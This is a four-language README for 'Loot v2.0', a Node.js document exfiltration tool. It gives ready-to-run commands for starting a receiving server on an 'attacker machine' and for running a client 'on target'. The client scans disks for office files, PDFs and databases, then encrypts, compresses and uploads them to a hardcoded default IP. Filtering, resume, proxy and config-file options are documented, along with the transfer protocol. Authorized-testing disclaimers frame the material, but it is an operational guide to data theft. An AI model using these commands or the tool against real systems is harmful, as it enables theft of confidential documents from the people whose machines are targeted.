# 🎯 Loot v2.0 — File Exfiltration & Speed Testing Tool

> ⚠️ **DISCLAIMER / إخلاء مسؤولية / Descargo de responsabilidad / Avertissement**
>
> This tool is for **authorized security testing, red team engagements, and lab environments only**.
> Using it without written permission is illegal. The authors are not responsible for misuse.
>
> هذه الأداة **للاستخدام في الاختبارات الأمنية المصرح بها فقط**. الاستخدام بدون تصريح كتابي غير قانوني.
>
> Esta herramienta es **solo para pruebas de seguridad autorizadas**. El uso no autorizado es ilegal.
>
> Cet outil est **réservé aux tests de sécurité autorisés**. Toute utilisation non autorisée est illégale.

---

## 🌍 Languages / اللغات / Idiomas / Langues

- [🇬🇧 English](#-english)
- [🇸🇦 العربية](#-العربية)
- [🇪🇸 Español](#-español)
- [🇫🇷 Français](#-français)

---

# 🇬🇧 English

## What is Loot?

**Loot** is a fast, encrypted file exfiltration and transfer tool built with pure Node.js (zero dependencies). It scans disks for target document types, uploads them to a remote server with optional AES-256-GCM encryption, gzip compression, resume support, and SHA256 verification.

## Features

- 🔍 **Fast disk scanning** — parallel-ready walker with live progress bar
- 📦 **Target types** — pdf, doc, docx, xls, xlsx, xlsm, xlm, docm, accd, accdb, txt, dotm, dotx, xltx, xlsb, ppt, pptx, potx, ppsx
- 🔐 **AES-256-GCM encryption** — password-derived key (scrypt)
- 🗜️ **Gzip compression** — level 1 (fast) for 2-5x speed boost
- 🔁 **Resume** — skip already uploaded files
- ✅ **SHA256 verification** — end-to-end integrity check
- 🎯 **Advanced filters** — size, date, regex, include/exclude paths
- 📊 **Rich progress** — dual bar (current file + total), ETA, speed
- 📄 **HTML report** — beautiful dark-themed report with CSS
- 📤 **Export** — JSON / CSV
- 🌐 **Proxy support** — HTTP proxy (CONNECT)
- ⚙️ **Config file** — `loot.config.json`
- 📝 **Log file** — write all output to a file
- 🔗 **Aliases** — `-s`, `-l`, `-t`, `-h`, `-p`, `-q`, `-e`, `-pw`, `-c`

## Installation

```bash
# No npm install needed — pure Node.js
git clone <repo>
cd loot
node loot.js --help
```

Requires **Node.js 18+**.

## Quick Start

### 1. Start the server (on attacker machine)

```bash
node server.js -lport 2222 -save-path ./received -password="secret" -token="mytoken"
```

### 2. Run on target

```bash
# Scan and show status
node loot.js -status

# Loot all documents, encrypted + compressed
node loot.js -loot all -encryption -password="secret" -token="mytoken" -compress -h 100.118.5.59 -p 2222

# Loot specific types
node loot.js -loot docx++xlsx -encryption -password="secret" -h 100.118.5.59 -p 2222

# Speed test (1GB)
node loot.js -test 1GB -h 100.118.5.59 -p 2222
```

## Commands Reference

### Server (`server.js`)

| Flag | Description | Default |
|------|-------------|---------|
| `-lport <port>` | Listen port | `2222` |
| `-save-path <dir>` | Where to save files | `./received` |
| `-password <pw>` | Decryption password (required if client encrypts) | — |
| `-token <tok>` | Auth token (client must match) | — |
| `-quiet` | Disable verbose logs | off |

### Client (`loot.js`)

#### Connection
| Flag | Alias | Description |
|------|-------|-------------|
| `-lhost <ip>` | `-h` | Server IP (default `100.118.5.59`) |
| `-lport <port>` | `-p` | Server port (default `2222`) |
| `-proxy http://host:port` | — | HTTP proxy |

#### Commands
| Flag | Alias | Description |
|------|-------|-------------|
| `-status` | `-s` | Scan + save result (deletes old) |
| `-status.old` | — | Show last saved result |
| `-diff` | — | Compare current scan with saved |
| `-export json\|csv` | — | Export saved result |
| `-report html` | — | Generate HTML+CSS report |
| `-loot <opt>` | `-l` | Scan + upload (`all\|pdf\|docx++xlsx`) |
| `-test [size]` | `-t` | Speed test (default 1GB) |

#### Encryption / Compression
| Flag | Alias | Description |
|------|-------|-------------|
| `-encryption` | `-e` | Enable AES-256-GCM |
| `-password="..."` | `-pw` | Encryption password |
| `-compress` | `-c` | Enable gzip |
| `-hash` | — | SHA256 verification |
| `-resume` | — | Skip already uploaded files |
| `-retry N` | — | Retry count (default 3) |

#### Filters
| Flag | Description |
|------|-------------|
| `-filter "regex"` | Filter by filename |
| `-min-size 1MB` | Ignore smaller |
| `-max-size 100MB` | Ignore larger |
| `-newer-than 7d` | Modified in last 7 days |
| `-older-than 30d` | Modified before 30 days |
| `-include "C:\Users"` | Scan only these paths |
| `-exclude "C:\Windows"` | Skip these paths |

#### Misc
| Flag | Description |
|------|-------------|
| `-config loot.config.json` | Load config file |
| `-log loot.log` | Write logs to file |
| `-stats` | Show live stats |
| `-quiet` / `-q` | No progress bar |
| `--keep` | Keep test file on server |

## Config File Example

```json
{
  "lhost": "100.118.5.59",
  "lport": "2222",
  "password": "secret",
  "token": "mytoken",
  "encryption": true,
  "compress": true,
  "hash": true,
  "resume": true
}
```

Save as `loot.config.json` — values are used automatically when flags are omitted.

## How It Works

```
┌─────────────┐        TCP         ┌─────────────┐
│  loot.js    │ ─────────────────▶ │  server.js  │
│  (target)   │   encrypted        │  (attacker) │
│             │   compressed       │             │
│  scan →     │   chunked          │  decrypt →  │
│  encrypt →  │                    │  gunzip →   │
│  gzip →     │                    │  verify →   │
│  send       │                    │  save       │
└─────────────┘                    └─────────────┘
```

Protocol: simple text header + raw bytes stream.
- `HELLO LOOT_CLIENT v2.0 [AUTH=...]` → `OK hello`
- `<size>\t<path>\t<flags>` → `OK`
- raw bytes → `AUTHTAG <b64>` → `OK done` → `OK HASH <hex>`

## Performance Tips

1. **Enable compression** — 2-5x faster for text files
2. **Use `-resume`** — never re-upload on disconnect
3. **Tune TCP** (Linux server):
```bash
sudo sysctl -w net.core.rmem_max=134217728
sudo sysctl -w net.core.wmem_max=134217728
sudo sysctl -w net.ipv4.tcp_rmem="4096 87380 134217728"
sudo sysctl -w net.ipv4.tcp_wmem="4096 65536 134217728"
```
4. **Fast disk** — avoid USB HDD if possible
5. **`-test 1GB`** first to benchmark

## License

MIT — use responsibly.

---

# 🇸🇦 العربية

## ما هو Loot؟

**Loot** أداة سريعة لنقل واستخراج الملفات مع تشفير قوي، مبنية بـ Node.js خالص (بدون dependencies). تمسح الأقراص بحثاً عن أنواع مستندات محددة، وترفعها لسيرفر بعيد مع خيارات: تشفير AES-256-GCM، ضغط gzip، استئناف، تحقق SHA256.

## الميزات

- 🔍 **مسح سريع** — مع شريط تقدم حي
- 📦 **الأنواع المستهدفة** — pdf, doc, docx, xls, xlsx, xlsm, xlm, docm, accd, accdb, txt, dotm, dotx, xltx, xlsb, ppt, pptx, potx, ppsx
- 🔐 **تشفير AES-256-GCM** — مفتاح مشتق من كلمة مرور (scrypt)
- 🗜️ **ضغط Gzip** — مستوى 1 (سريع) لسرعة 2-5x
- 🔁 **استئناف** — تخطي الملفات المرفوعة سابقاً
- ✅ **تحقق SHA256** — سلامة البيانات من الطرف للطرف
- 🎯 **فلترة متقدمة** — الحجم، التاريخ، regex، include/exclude
- 📊 **تقدم غني** — شريطان (الملف الحالي + الإجمالي)، ETA، سرعة
- 📄 **تقرير HTML** — تقرير جميل بثيم داكن + CSS
- 📤 **تصدير** — JSON / CSV
- 🌐 **دعم Proxy** — HTTP proxy (CONNECT)
- ⚙️ **ملف إعدادات** — `loot.config.json`
- 📝 **سجل ملف** — اكتب كل المخرجات لملف
- 🔗 **اختصارات** — `-s`, `-l`, `-t`, `-h`, `-p`, `-q`, `-e`, `-pw`, `-c`

## التثبيت

```bash
# لا حاجة لـ npm install — Node.js خالص
git clone <repo>
cd loot
node loot.js --help
```

يتطلب **Node.js 18+**.

## البدء السريع

### 1. تشغيل السيرفر (على جهاز المهاجم)

```bash
node server.js -lport 2222 -save-path ./received -password="secret" -token="mytoken"
```

### 2. التشغيل على الهدف

```bash
# مسح وعرض الحالة
node loot.js -status

# رفع كل المستندات، مشفرة + مضغوطة
node loot.js -loot all -encryption -password="secret" -token="mytoken" -compress -h 100.118.5.59 -p 2222

# رفع أنواع محددة
node loot.js -loot docx++xlsx -encryption -password="secret" -h 100.118.5.59 -p 2222

# اختبار سرعة (1GB)
node loot.js -test 1GB -h 100.118.5.59 -p 2222
```

## مرجع الأوامر

### السيرفر (`server.js`)

| الخيار | الوصف | افتراضي |
|--------|-------|---------|
| `-lport <port>` | منفذ الاستماع | `2222` |
| `-save-path <dir>` | مجلد الحفظ | `./received` |
| `-password <pw>` | كلمة فك التشفير | — |
| `-token <tok>` | توكن المصادقة | — |
| `-quiet` | إخفاء السجلات | معطّل |

### العميل (`loot.js`)

#### الاتصال
| الخيار | اختصار | الوصف |
|--------|--------|-------|
| `-lhost <ip>` | `-h` | IP السيرفر (افتراضي `100.118.5.59`) |
| `-lport <port>` | `-p` | منفذ السيرفر (افتراضي `2222`) |
| `-proxy http://host:port` | — | HTTP proxy |

#### الأوامر
| الخيار | اختصار | الوصف |
|--------|--------|-------|
| `-status` | `-s` | مسح + حفظ (يحذف القديم) |
| `-status.old` | — | عرض آخر نتيجة محفوظة |
| `-diff` | — | مقارنة مع المسح السابق |
| `-export json\|csv` | — | تصدير النتيجة |
| `-report html` | — | تقرير HTML+CSS |
| `-loot <opt>` | `-l` | مسح + رفع (`all\|pdf\|docx++xlsx`) |
| `-test [size]` | `-t` | اختبار سرعة (افتراضي 1GB) |

#### التشفير / الضغط
| الخيار | اختصار | الوصف |
|--------|--------|-------|
| `-encryption` | `-e` | تفعيل AES-256-GCM |
| `-password="..."` | `-pw` | كلمة مرور التشفير |
| `-compress` | `-c` | تفعيل gzip |
| `-hash` | — | تحقق SHA256 |
| `-resume` | — | تخطي المرفوع سابقاً |
| `-retry N` | — | عدد المحاولات (افتراضي 3) |

#### الفلترة
| الخيار | الوصف |
|--------|-------|
| `-filter "regex"` | فلترة بالاسم |
| `-min-size 1MB` | تجاهل الأصغر |
| `-max-size 100MB` | تجاهل الأكبر |
| `-newer-than 7d` | معدّل خلال آخر 7 أيام |
| `-older-than 30d` | معدّل قبل 30 يوم |
| `-include "C:\Users"` | مسح مسارات محددة فقط |
| `-exclude "C:\Windows"` | استثناء مسارات |

#### أخرى
| الخيار | الوصف |
|--------|-------|
| `-config loot.config.json` | ملف إعدادات |
| `-log loot.log` | سجل ملف |
| `-stats` | إحصائيات حية |
| `-quiet` / `-q` | بدون progress |
| `--keep` | إبقاء ملف الاختبار على السيرفر |

## مثال ملف الإعدادات

```json
{
  "lhost": "100.118.5.59",
  "lport": "2222",
  "password": "secret",
  "token": "mytoken",
  "encryption": true,
  "compress": true,
  "hash": true,
  "resume": true
}
```

احفظه باسم `loot.config.json` — تُستخدم القيم تلقائياً عند غياب الخيارات.

## كيف يعمل؟

```
┌─────────────┐        TCP         ┌─────────────┐
│  loot.js    │ ─────────────────▶ │  server.js  │
│  (الهدف)    │   مشفر             │  (المهاجم)  │
│             │   مضغوط            │             │
│  مسح →      │   مقسّم            │  فك تشفير → │
│  تشفير →    │                    │  gunzip →   │
│  gzip →     │                    │  تحقق →     │
│  إرسال      │                    │  حفظ        │
└─────────────┘                    └─────────────┘
```

البروتوكول: header نصي + بيانات خام.
- `HELLO LOOT_CLIENT v2.0 [AUTH=...]` → `OK hello`
- `<size>\t<path>\t<flags>` → `OK`
- raw bytes → `AUTHTAG <b64>` → `OK done` → `OK HASH <hex>`

## نصائح الأداء

1. **فعّل الضغط** — أسرع 2-5x للملفات النصية
2. **استخدم `-resume`** — لا تعد رفع عند الانقطاع
3. **اضبط TCP** (سيرفر Linux):
```bash
sudo sysctl -w net.core.rmem_max=134217728
sudo sysctl -w net.core.wmem_max=134217728
sudo sysctl -w net.ipv4.tcp_rmem="4096 87380 134217728"
sudo sysctl -w net.ipv4.tcp_wmem="4096 65536 134217728"
```
4. **قرص سريع** — تجنب USB HDD إن أمكن
5. **`-test 1GB`** أولاً للقياس

## الترخيص

MIT — استخدم بمسؤولية.

---

# 🇪🇸 Español

## ¿Qué es Loot?

**Loot** es una herramienta rápida de exfiltración y transferencia de archivos construida con Node.js puro (sin dependencias). Escanea discos en busca de tipos de documentos objetivo y los sube a un servidor remoto con cifrado AES-256-GCM opcional, compresión gzip, soporte de reanudación y verificación SHA256.

## Características

- 🔍 **Escaneo rápido** — con barra de progreso en vivo
- 📦 **Tipos objetivo** — pdf, doc, docx, xls, xlsx, xlsm, xlm, docm, accd, accdb, txt, dotm, dotx, xltx, xlsb, ppt, pptx, potx, ppsx
- 🔐 **Cifrado AES-256-GCM** — clave derivada de contraseña (scrypt)
- 🗜️ **Compresión Gzip** — nivel 1 (rápido) para 2-5x velocidad
- 🔁 **Reanudación** — omitir archivos ya subidos
- ✅ **Verificación SHA256** — integridad extremo a extremo
- 🎯 **Filtros avanzados** — tamaño, fecha, regex, include/exclude
- 📊 **Progreso enriquecido** — doble barra, ETA, velocidad
- 📄 **Informe HTML** — informe con tema oscuro + CSS
- 📤 **Exportar** — JSON / CSV
- 🌐 **Soporte Proxy** — HTTP proxy (CONNECT)
- ⚙️ **Archivo de configuración** — `loot.config.json`
- 📝 **Archivo de log** — escribe toda la salida a un archivo
- 🔗 **Alias** — `-s`, `-l`, `-t`, `-h`, `-p`, `-q`, `-e`, `-pw`, `-c`

## Instalación

```bash
# No se necesita npm install — Node.js puro
git clone <repo>
cd loot
node loot.js --help
```

Requiere **Node.js 18+**.

## Inicio Rápido

### 1. Iniciar el servidor

```bash
node server.js -lport 2222 -save-path ./received -password="secret" -token="mytoken"
```

### 2. Ejecutar en el objetivo

```bash
# Escanear y mostrar estado
node loot.js -status

# Subir todos los documentos, cifrados + comprimidos
node loot.js -loot all -encryption -password="secret" -token="mytoken" -compress -h 100.118.5.59 -p 2222

# Subir tipos específicos
node loot.js -loot docx++xlsx -encryption -password="secret" -h 100.118.5.59 -p 2222

# Prueba de velocidad (1GB)
node loot.js -test 1GB -h 100.118.5.59 -p 2222
```

## Referencia de Comandos

### Servidor (`server.js`)

| Opción | Descripción | Por defecto |
|--------|-------------|-------------|
| `-lport <port>` | Puerto de escucha | `2222` |
| `-save-path <dir>` | Dónde guardar | `./received` |
| `-password <pw>` | Contraseña de descifrado | — |
| `-token <tok>` | Token de autenticación | — |
| `-quiet` | Desactivar logs | off |

### Cliente (`loot.js`)

#### Conexión
| Opción | Alias | Descripción |
|--------|-------|-------------|
| `-lhost <ip>` | `-h` | IP del servidor (defecto `100.118.5.59`) |
| `-lport <port>` | `-p` | Puerto del servidor (defecto `2222`) |
| `-proxy http://host:port` | — | HTTP proxy |

#### Comandos
| Opción | Alias | Descripción |
|--------|-------|-------------|
| `-status` | `-s` | Escanear + guardar (borra el anterior) |
| `-status.old` | — | Mostrar último resultado guardado |
| `-diff` | — | Comparar con el escaneo anterior |
| `-export json\|csv` | — | Exportar resultado |
| `-report html` | — | Informe HTML+CSS |
| `-loot <opt>` | `-l` | Escanear + subir (`all\|pdf\|docx++xlsx`) |
| `-test [size]` | `-t` | Prueba de velocidad (defecto 1GB) |

#### Cifrado / Compresión
| Opción | Alias | Descripción |
|--------|-------|-------------|
| `-encryption` | `-e` | Activar AES-256-GCM |
| `-password="..."` | `-pw` | Contraseña de cifrado |
| `-compress` | `-c` | Activar gzip |
| `-hash` | — | Verificación SHA256 |
| `-resume` | — | Omitir archivos ya subidos |
| `-retry N` | — | Reintentos (defecto 3) |

#### Filtros
| Opción | Descripción |
|--------|-------------|
| `-filter "regex"` | Filtrar por nombre |
| `-min-size 1MB` | Ignorar más pequeños |
| `-max-size 100MB` | Ignorar más grandes |
| `-newer-than 7d` | Modificados en últimos 7 días |
| `-older-than 30d` | Modificados antes de 30 días |
| `-include "C:\Users"` | Escanear solo estas rutas |
| `-exclude "C:\Windows"` | Omitir estas rutas |

#### Varios
| Opción | Descripción |
|--------|-------------|
| `-config loot.config.json` | Archivo de configuración |
| `-log loot.log` | Archivo de log |
| `-stats` | Estadísticas en vivo |
| `-quiet` / `-q` | Sin barra de progreso |
| `--keep` | Mantener archivo de prueba en servidor |

## Ejemplo de Configuración

```json
{
  "lhost": "100.118.5.59",
  "lport": "2222",
  "password": "secret",
  "token": "mytoken",
  "encryption": true,
  "compress": true,
  "hash": true,
  "resume": true
}
```

Guarda como `loot.config.json` — los valores se usan automáticamente si faltan flags.

## Cómo Funciona

```
┌─────────────┐        TCP         ┌─────────────┐
│  loot.js    │ ─────────────────▶ │  server.js  │
│  (objetivo) │   cifrado          │  (atacante) │
│             │   comprimido       │             │
│  escanear → │   troceado         │  descifrar →│
│  cifrar →   │                    │  gunzip →   │
│  gzip →     │                    │  verificar →│
│  enviar     │                    │  guardar    │
└─────────────┘                    └─────────────┘
```

Protocolo: cabecera de texto + flujo de bytes.
- `HELLO LOOT_CLIENT v2.0 [AUTH=...]` → `OK hello`
- `<size>\t<path>\t<flags>` → `OK`
- bytes → `AUTHTAG <b64>` → `OK done` → `OK HASH <hex>`

## Consejos de Rendimiento

1. **Activa compresión** — 2-5x más rápido en texto
2. **Usa `-resume`** — no re-subir al desconectar
3. **Ajusta TCP** (servidor Linux):
```bash
sudo sysctl -w net.core.rmem_max=134217728
sudo sysctl -w net.core.wmem_max=134217728
sudo sysctl -w net.ipv4.tcp_rmem="4096 87380 134217728"
sudo sysctl -w net.ipv4.tcp_wmem="4096 65536 134217728"
```
4. **Disco rápido** — evita HDD USB si es posible
5. **`-test 1GB`** primero para medir

## Licencia

MIT — usa con responsabilidad.

---

# 🇫🇷 Français

## Qu'est-ce que Loot ?

**Loot** est un outil rapide d'exfiltration et de transfert de fichiers construit en Node.js pur (sans dépendances). Il scanne les disques à la recherche de types de documents cibles et les téléverse vers un serveur distant avec chiffrement AES-256-GCM optionnel, compression gzip, reprise et vérification SHA256.

## Fonctionnalités

- 🔍 **Scan rapide** — avec barre de progression en direct
- 📦 **Types cibles** — pdf, doc, docx, xls, xlsx, xlsm, xlm, docm, accd, accdb, txt, dotm, dotx, xltx, xlsb, ppt, pptx, potx, ppsx
- 🔐 **Chiffrement AES-256-GCM** — clé dérivée d'un mot de passe (scrypt)
- 🗜️ **Compression Gzip** — niveau 1 (rapide) pour 2-5x vitesse
- 🔁 **Reprise** — ignorer les fichiers déjà téléversés
- ✅ **Vérification SHA256** — intégrité de bout en bout
- 🎯 **Filtres avancés** — taille, date, regex, include/exclude
- 📊 **Progression enrichie** — double barre, ETA, vitesse
- 📄 **Rapport HTML** — rapport sombre + CSS
- 📤 **Export** — JSON / CSV
- 🌐 **Support Proxy** — HTTP proxy (CONNECT)
- ⚙️ **Fichier de configuration** — `loot.config.json`
- 📝 **Fichier log** — écrire toute la sortie dans un fichier
- 🔗 **Alias** — `-s`, `-l`, `-t`, `-h`, `-p`, `-q`, `-e`, `-pw`, `-c`

## Installation

```bash
# Pas besoin de npm install — Node.js pur
git clone <repo>
cd loot
node loot.js --help
```

Nécessite **Node.js 18+**.

## Démarrage Rapide

### 1. Démarrer le serveur

```bash
node server.js -lport 2222 -save-path ./received -password="secret" -token="mytoken"
```

### 2. Exécuter sur la cible

```bash
# Scanner et afficher le statut
node loot.js -status

# Téléverser tous les documents, chiffrés + compressés
node loot.js -loot all -encryption -password="secret" -token="mytoken" -compress -h 100.118.5.59 -p 2222

# Téléverser des types spécifiques
node loot.js -loot docx++xlsx -encryption -password="secret" -h 100.118.5.59 -p 2222

# Test de vitesse (1GB)
node loot.js -test 1GB -h 100.118.5.59 -p 2222
```

## Référence des Commandes

### Serveur (`server.js`)

| Option | Description | Défaut |
|--------|-------------|--------|
| `-lport <port>` | Port d'écoute | `2222` |
| `-save-path <dir>` | Dossier de sauvegarde | `./received` |
| `-password <pw>` | Mot de passe de déchiffrement | — |
| `-token <tok>` | Token d'authentification | — |
| `-quiet` | Désactiver les logs | off |

### Client (`loot.js`)

#### Connexion
| Option | Alias | Description |
|--------|-------|-------------|
| `-lhost <ip>` | `-h` | IP du serveur (défaut `100.118.5.59`) |
| `-lport <port>` | `-p` | Port du serveur (défaut `2222`) |
| `-proxy http://host:port` | — | HTTP proxy |

#### Commandes
| Option | Alias | Description |
|--------|-------|-------------|
| `-status` | `-s` | Scanner + sauvegarder (supprime l'ancien) |
| `-status.old` | — | Afficher le dernier résultat sauvegardé |
| `-diff` | — | Comparer avec le scan précédent |
| `-export json\|csv` | — | Exporter le résultat |
| `-report html` | — | Rapport HTML+CSS |
| `-loot <opt>` | `-l` | Scanner + téléverser (`all\|pdf\|docx++xlsx`) |
| `-test [size]` | `-t` | Test de vitesse (défaut 1GB) |

#### Chiffrement / Compression
| Option | Alias | Description |
|--------|-------|-------------|
| `-encryption` | `-e` | Activer AES-256-GCM |
| `-password="..."` | `-pw` | Mot de passe de chiffrement |
| `-compress` | `-c` | Activer gzip |
| `-hash` | — | Vérification SHA256 |
| `-resume` | — | Ignorer les fichiers déjà téléversés |
| `-retry N` | — | Nombre de tentatives (défaut 3) |

#### Filtres
| Option | Description |
|--------|-------------|
| `-filter "regex"` | Filtrer par nom |
| `-min-size 1MB` | Ignorer les plus petits |
| `-max-size 100MB` | Ignorer les plus grands |
| `-newer-than 7d` | Modifiés dans les 7 derniers jours |
| `-older-than 30d` | Modifiés avant 30 jours |
| `-include "C:\Users"` | Scanner uniquement ces chemins |
| `-exclude "C:\Windows"` | Ignorer ces chemins |

#### Divers
| Option | Description |
|--------|-------------|
| `-config loot.config.json` | Fichier de configuration |
| `-log loot.log` | Fichier log |
| `-stats` | Statistiques en direct |
| `-quiet` / `-q` | Sans barre de progression |
| `--keep` | Garder le fichier de test sur le serveur |

## Exemple de Configuration

```json
{
  "lhost": "100.118.5.59",
  "lport": "2222",
  "password": "secret",
  "token": "mytoken",
  "encryption": true,
  "compress": true,
  "hash": true,
  "resume": true
}
```

Enregistrez sous `loot.config.json` — les valeurs sont utilisées automatiquement si les flags sont absents.

## Comment ça marche

```
┌─────────────┐        TCP         ┌─────────────┐
│  loot.js    │ ─────────────────▶ │  server.js  │
│  (cible)    │   chiffré          │  (attaquant)│
│             │   compressé        │             │
│  scanner →  │   découpé          │  déchiffrer→│
│  chiffrer → │                    │  gunzip →   │
│  gzip →     │                    │  vérifier → │
│  envoyer    │                    │  sauvegarder│
└─────────────┘                    └─────────────┘
```

Protocole : en-tête texte + flux d'octets bruts.
- `HELLO LOOT_CLIENT v2.0 [AUTH=...]` → `OK hello`
- `<size>\t<path>\t<flags>` → `OK`
- octets → `AUTHTAG <b64>` → `OK done` → `OK HASH <hex>`

## Conseils de Performance

1. **Activer la compression** — 2-5x plus rapide pour le texte
2. **Utiliser `-resume`** — ne pas re-téléverser en cas de coupure
3. **Ajuster TCP** (serveur Linux) :
```bash
sudo sysctl -w net.core.rmem_max=134217728
sudo sysctl -w net.core.wmem_max=134217728
sudo sysctl -w net.ipv4.tcp_rmem="4096 87380 134217728"
sudo sysctl -w net.ipv4.tcp_wmem="4096 65536 134217728"
```
4. **Disque rapide** — éviter HDD USB si possible
5. **`-test 1GB`** d'abord pour mesurer

## Licence

MIT — à utiliser de manière responsable.

---

## 🔗 Related / ذات صلة / Relacionado / Associé

- **Node.js** — https://nodejs.org
- **MIT License** — https://opensource.org/licenses/MIT

---

<p align="center">
  <b>Loot v2.0</b> — Built with ❤️ and pure Node.js<br>
  <i>Use only on systems you own or have written permission to test.</i>
</p>
